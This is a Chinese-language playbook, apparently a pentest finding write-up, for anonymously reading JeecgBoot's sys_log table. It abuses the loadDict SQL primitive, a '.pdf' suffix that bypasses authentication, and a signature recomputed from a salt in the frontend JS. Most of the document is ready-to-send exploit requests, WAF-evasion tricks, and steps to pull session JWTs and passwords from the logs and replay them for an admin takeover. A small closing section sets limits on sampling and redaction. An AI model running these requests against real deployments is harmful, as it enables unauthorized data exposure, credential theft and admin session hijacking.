# JeecgBoot loadDict 匿名整表读 sys_log（历史 JWT / 堆栈 / 内部端点）

## 一句话
在已打通的 `loadDict` 任意只读 SQL 原语上，`sys_log` 这张「日志表」不在敏感表和敏感字段规则内，
零 Cookie / 零 Token 即可整列读出：`request_url`（后台真实端点）、`request_param`（完整 Java 异常堆栈 +
MyBatis SQL）、`method`（部分行承载完整请求参数字符串，内含历史会话 JWT）、`username`、`create_time`、`ip`。
它同时是「侦察金矿」和「票据来源」，但票据通常已过期 —— **能不能升级为后台接管，取决于验活结果，不要凭
「日志里有 admin 的 token」直接写接管。**

## 0. 前置（缺一不可）
1. JeecgBoot 3.x / Pro 3.9.x，API 前缀 `/jeecgboot`（从 `/_app.config.js` 的 `VITE_GLOB_API_URL` 取）。
2. ShiroConfig 静态后缀 anon 生效：路径最后一段带 `.pdf` / `.js` 即不要求 token。
3. 前端匿名可读 `/js/signMd5Utils-<hash>.js`，其中含硬编码盐与 `getSign()`。
4. 服务端开启 X-Sign 校验（无签名会回 `code:500 "Sign签名校验失败，请求参数不完整！"`）。
5. `dictCode` 语法固定 4 段：`{表名},{text列},{value列},{条件}`。**第 4 段条件原样拼进 WHERE，且不能出现逗号**
   （逗号会被当作第 5 段切片，回「字典Code格式不正确」）。

## 1. 签名算法（离线复算，无需登录）
```
x-path-variable = 路径最后一段（整个 dictCode，逐字，含 && ( ) . = 空格）
SIGN = MD5( JSON.stringify( sortAsc({ "x-path-variable": <dictCode>, "pageSize": "<N>" }) ) + SALT ).toUpperCase()
头：X-Sign: <SIGN>   X-TIMESTAMP: <13 位毫秒>   X-Version: v3
```
签名输入必须与实际发出去的路径段逐字一致；不要二次 URL 编码。SALT 从 `signMd5Utils-*.js` 里取
（同族实例常见一个 32 位小写串，逐实例读文件为准，不要照抄别处的值）。

## 2. 复现四发（串行 ≥2.5s，`--noproxy '*'`）

### ① 正控：原语是否可用
```
GET /jeecgboot/sys/dict/loadDict/sys_dict,dict_name,id,1=1 ORDER BY @x.pdf?pageSize=3
```
→ `200 {"code":0,"result":[{"text":...,"value":...}],"success":true}`

### ② 确认 sys_log 未被敏感规则拦截
```
GET /jeecgboot/sys/dict/loadDict/sys_log,request_url,id,1=1 ORDER BY @x.pdf?pageSize=5
```
→ `200 code:0`，`result[].text` 形如 `/jeecg-boot//advert/callback/list?domainId=...`
（真实内部端点直接暴露）
反例：`code:500 "系统设置了安全规则，敏感表和敏感字段禁止查询"` = 该实例把 sys_log 加进了规则，本条止步。

### ③ 取堆栈 / SQL / 类名（侦察价值最高）
```
GET /jeecgboot/sys/dict/loadDict/sys_log,request_url,request_param,1=1 ORDER BY @x.pdf?pageSize=20
```
→ `value` 列回 `org.springframework...` 完整异常堆栈 + 拼接后的 MyBatis SQL，
可直接读出内部类名、Mapper 名、表名与字段名，用于后续定向打点。

### ④ 捞历史会话 JWT（无逗号写法）
```
GET /jeecgboot/sys/dict/loadDict/sys_log,request_url,method,POSITION('eyJ' IN method) ORDER BY @x.pdf?pageSize=200
```
→ `method` 列形如 `pageSize=5&token=eyJhbGciOiJIUzI1NiJ9.eyJ1c2VybmFtZSI6...`；
取 `eyJ` 段 base64url 解码 payload，看 `username` / `clientType` / `exp`。
（`POSITION(...)` 不含逗号，可在第 4 段安全使用。）

### ⑤ 顺带判「有没有真实口令顺手漏进来」
```
GET /jeecgboot/sys/dict/loadDict/sys_log,request_url,method,POSITION('password' IN method) ORDER BY @x.pdf?pageSize=200
```
经验：命中的几乎全是此前其他测试者留下的探针（`admin/password=123456`、`<user>/Abc12345` 之类），
不要当成真实运营口令写进报告。

## 3. 判据与验活（决定定级）
| 现象 | 含义 |
|---|---|
| `200 code:0` + result 数组有值 | sys_log 可匿名读，信息泄露成立 |
| `code:500 敏感表和敏感字段禁止查询` | 被规则挡，本条不适用 |
| `401 / 93B "token为空!"` | 路径末尾没带 anon 后缀，或前缀猜错 |
| `code:500 Sign签名校验失败` | 盐错 / 路径段被编码 / JSON 空格 |

**验活（必做，决定是 informational 还是 Critical）**
```
GET /jeecgboot/sys/user/list?pageSize=5
X-Access-Token: <从 sys_log 取到的 token>
```
- `200` + 用户列表 → 真实有效会话，升级为管理后台接管（Critical）。
- `401 {"message":"Token失效，请重新登录!"}` → 票据过期。
- `401 {"message":"用户不存在!"}` → 账号已被删除/改名。

实测本族实例（finding_id=901）中，sys_log 里捞出的所有 JWT（含 admin 与多个运营/集成账号）
`exp` 均已过期，复打 `/sys/user/list` 全部 401，因此**只能定信息泄露（medium），不能写后台失陷**。
这也是一条有价值的负面结论：sys_log 的 JWT 一般随日志留存期一起"变旧"，别把重放当默认路径，
先解码看 `exp`，再决定是否值得发请求。

## 4. 影响写法
- 读：`sys_log` 长期留存期内，任何无凭据者可批量导出内部端点、内部类名/SQL、运营与集成账号名、
  登录 IP，以及历史会话 JWT —— 持续性非预期敏感信息暴露面。
- 写：loadDict 为只读原语，本条不涉及数据篡改（写面见同族 `advert/index/addMessage` 条目）。
- 关联：若确实捞到未过期 token，走 `/sys/user/list`、`/sys/user/getUserInfo` 继续验证，并按
  「垂直访问控制/认证绕过」单独成条，不要与信息泄露混写。

## 5. 失败与误判原因
1. 本机挂系统代理/TUN：代理页返回 200 HTML 被误判成功 → 一律 `--noproxy '*'`、`trust_env=False`。
2. `dictCode` 中混入逗号 → 切成 5 段报「字典Code格式不正确」。
3. 条件里用 `AND` / `SELECT` / `load_file(` / `@@` → 被值过滤器挡（改 `&&`，把函数藏进 `ORDER BY @x.pdf` 变量名）。
4. 表名照搬：部分二开改名（如 `sys_log_v2`），先用 `information_schema.tables` 确认真实表名。
5. 只看 `request_url` 就下结论：真正的 JWT 在 `method` / `request_param` 列里，必须专门过滤（`POSITION('eyJ' IN ...)`）。

## 6. 取数纪律
只取样本（≤50 行），不导出全表；JWT 只解码不改不重放高危接口；账号名、IP、token 在报告正文中脱敏。